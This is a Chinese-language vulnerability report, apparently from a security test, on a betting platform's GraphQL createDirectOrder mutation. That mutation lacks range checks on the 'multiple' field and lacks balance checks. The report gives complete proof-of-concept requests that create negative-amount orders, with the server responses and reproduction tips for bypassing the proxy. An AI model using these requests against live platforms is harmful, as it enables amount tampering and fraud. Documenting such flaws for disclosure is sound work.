# PWA /graphql createDirectOrder：multiple 无范围校验 + 不校验余额

## 0. 环境约定
- 端点：`POST https://<pwa-host>/graphql`（Apollo GraphQL，HTTP/2）
- 头：`Content-Type: application/json`、`Authorization: Bearer <PWA JWT>`
- 直连：`requests.Session().trust_env = False` 或 `curl --noproxy '*'`
- 本账户余额为 0 亦可复现；全程只操作自有账号，不做任何提现/转账动作。

## 1. 基线：确认账户资金从零开始
```http
POST /graphql HTTP/2
Host: <pwa-host>
Content-Type: application/json
Authorization: Bearer <PWA JWT>

{"query":"query{user{balance userStatistics{todayBetAmountSum todayBetBalanceSum}}}"}
```
回显：
```json
{"data":{"user":{"balance":0,"userStatistics":{"todayBetAmountSum":0,"todayBetBalanceSum":0}}}}
```

## 2. 服务端接受负 multiple 并落库负金额订单
```http
POST /graphql HTTP/2
Host: <pwa-host>
Content-Type: application/json
Authorization: Bearer <PWA JWT>

{"query":"mutation{createDirectOrder(input:{lotteryId:\"190\",gameTypeId:\"14\",multiple:-1,betValue:\"1,1,1,1\",currencyUnit:\"Li\"}){_id amount orderStatus}}"}
```
回显（amount = multiple × betValue 之和，Li 为千分位）：
```json
{"data":{"createDirectOrder":{"_id":"<order_id>","amount":-0.001,"orderStatus":"UnBet"}}}
```

其余已实测形态（同一 mutation，只改 multiple / currencyUnit）：

| multiple | currencyUnit | 返回 amount | 账户余额 |
|---|---|---|---|
| -1 | Yuan | -1 | 0 |
| -1 | Li | -0.001 | 0 |
| 0 | Li | 0 | 0 |
| 100000 | Yuan | 100000 | 0 |

即：既没有 `multiple > 0` 的下界校验，也没有 `amount <= balance` 的余额校验。

## 3. 回读：订单落库、余额未变
```http
POST /graphql HTTP/2
Host: <pwa-host>
Content-Type: application/json
Authorization: Bearer <PWA JWT>

{"query":"query{user{balance userStatistics{todayBetAmountSum todayBetBalanceSum}} directOrderList(limit:1,offset:0,startTime:\"2026-11-01T00:00:00.000Z\",endTime:\"2030-01-01T00:00:00.000Z\"){amount orderStatus orderNo}}"}
```
回显：
```json
{"data":{"user":{"balance":0,"userStatistics":{"todayBetAmountSum":0,"todayBetBalanceSum":0}},
"directOrderList":[{"amount":-0.001,"orderStatus":"Failure","orderNo":null}]}}
```
余额与统计前后恒为 0 → 本轮无扣款、无结算。

## 4. 订单终态解释：上游拒投而非余额不足
```http
POST /graphql HTTP/2
Host: <pwa-host>
Content-Type: application/json
Authorization: Bearer <PWA JWT>

{"query":"query{directOrderDetail(orderId:\"<order_id>\"){amount orderStatus errMsg}}"}
```
回显：
```json
{"data":{"directOrderDetail":{"amount":0,"orderStatus":"Failure","errMsg":"您目前暂时无法进行下注，请洽客服"}}}
```
`amount=0` 的订单同样被拒，且错误文案是账号级禁令 → 失败原因在账号/上游通道，不在金额与余额。
因此本轮无法证明余额增减，资金影响不成立。

## 5. 定性
- 成立：`createDirectOrder` 对 `multiple` 无正负/零/上限校验，下单前不校验余额，非法金额订单真实持久化 —— 「负值交易 / 金额篡改」的记账层前置缺陷。
- 未成立（本轮）：资金影响。需换到能真实投注成功的账号/通道，再观察订单终态与 `user.balance` 是否变化。

## 6. 复现注意
1. 平台代理会改写 GraphQL 回包（假 200 / 空 data）——务必直连。
2. `lotteryId` / `gameTypeId` 必须是当前在线盘口真实值（PWA 前端 bundle 的彩种配置或已有注单里取），伪造值会回业务错误，与「无校验」混淆。
3. `currencyUnit` 影响 amount 的小数位（Li=千分位，Yuan=元），判断负值是否生效时先对齐币种。
4. 订单被上游统一拒投时全部是 Failure，不要把 Failure 误读为「服务端校验生效回滚」。